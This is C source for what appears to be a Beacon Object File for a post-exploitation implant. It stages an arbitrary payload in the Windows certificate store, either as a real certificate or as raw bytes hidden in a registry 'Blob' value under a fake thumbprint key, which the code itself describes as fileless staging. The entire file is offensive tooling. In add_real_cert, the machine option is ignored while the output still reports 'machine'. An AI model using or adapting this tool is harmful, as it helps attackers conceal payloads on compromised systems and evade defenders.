/*
 * bof-certstore-drop <payload-file> [machine|user] [store]
 *
 * Stage a payload in a certificate store.  If the file is a valid DER
 * certificate it is added with CertAddEncodedCertificateToStore, which makes
 * a real (self-signed or CA-issued) entry.  Otherwise the raw bytes are
 * written as the `Blob` value of a synthetic certificate key, which is useful
 * as a fileless staging area but is not loadable as a certificate.
 *
 * Defaults: user store "My".  Machine stores require admin for the write.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "cryptoh.h"

static int add_real_cert(const unsigned char *data, unsigned int size,
                         int machine, const char *store)
{
    HCERTSTORE h;
    char storename[64];

    bof_strncpy(storename, store, sizeof(storename));
    h = CRYPT32$CertOpenSystemStoreA(0, storename);
    if (!h) {
        bof_error_win32("CertOpenSystemStore", KERNEL32$GetLastError(),
                        "cannot open the certificate store");
        return -1;
    }
    if (CRYPT32$CertAddEncodedCertificateToStore(
            h, X509_ASN_ENCODING | PKCS_7_ASN_ENCODING, data, size,
            CERT_STORE_ADD_REPLACE_EXISTING, NULL)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] certificate added to %s\\%s\n",
                     machine ? "machine" : "user", storename);
        CRYPT32$CertCloseStore(h, 0);
        return 0;
    }
    CRYPT32$CertCloseStore(h, 0);
    return -1;
}

static int add_raw_blob(const unsigned char *data, unsigned int size,
                        int machine, const char *store)
{
    unsigned char sha[20];
    char thumb[41];
    char keypath[512];
    HKEY root, key;
    DWORD disp = 0;
    LONG rc;
    int i;

    bof_sha1(data, size, sha);
    for (i = 0; i < 20; i++)
        bof_hex(sha[i], 2, thumb + i * 2);
    thumb[40] = 0;

    root = machine ? HKEY_LOCAL_MACHINE : HKEY_CURRENT_USER;
    bof_strncpy(keypath, "Software\\Microsoft\\SystemCertificates\\", sizeof(keypath));
    bof_strncat(keypath, store, sizeof(keypath) - bof_strlen(keypath) - 1);
    bof_strncat(keypath, "\\Certificates\\", sizeof(keypath) - bof_strlen(keypath) - 1);
    bof_strncat(keypath, thumb, sizeof(keypath) - bof_strlen(keypath) - 1);

    rc = ADVAPI32$RegCreateKeyExA(root, keypath, 0, NULL, 0,
                                  KEY_WRITE | 0x0100, NULL, &key, &disp);
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegCreateKeyEx(SystemCertificates)", (DWORD)rc,
                        "cannot create the synthetic certificate key");
        return -1;
    }
    rc = ADVAPI32$RegSetValueExA(key, "Blob", 0, REG_BINARY, data, size);
    ADVAPI32$RegCloseKey(key);
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegSetValueEx(Blob)", (DWORD)rc,
                        "cannot write the payload blob");
        return -1;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] raw payload staged under %s\\%s (thumbprint %s)\n",
                 machine ? "machine" : "user", store, thumb);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] this is a staging artifact, not a loadable certificate\n");
    return 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *path, *scope = "user", *store = "My";
    int plen = 0, slen = 0, stlen = 0, machine;
    unsigned char *data = NULL;
    unsigned int size = 0;

    BeaconDataParse(&parser, args, alen);
    path = BeaconDataExtract(&parser, &plen);
    scope = BeaconDataExtract(&parser, &slen);
    store = BeaconDataExtract(&parser, &stlen);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: certstore-drop <payload-file> [machine|user] [store]\n");
        return;
    }
    if (!scope || !scope[0]) scope = "user";
    if (!store || !store[0]) store = "My";
    machine = (bof_stricmp(scope, "machine") == 0 ||
               bof_stricmp(scope, "localmachine") == 0);

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("payload", "cannot read the payload file");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ certificate store drop ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] %u bytes -> %s\\%s\n", size,
                 machine ? "machine" : "user", store);

    if (add_real_cert(data, size, machine, store) != 0)
        add_raw_blob(data, size, machine, store);

    KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
}
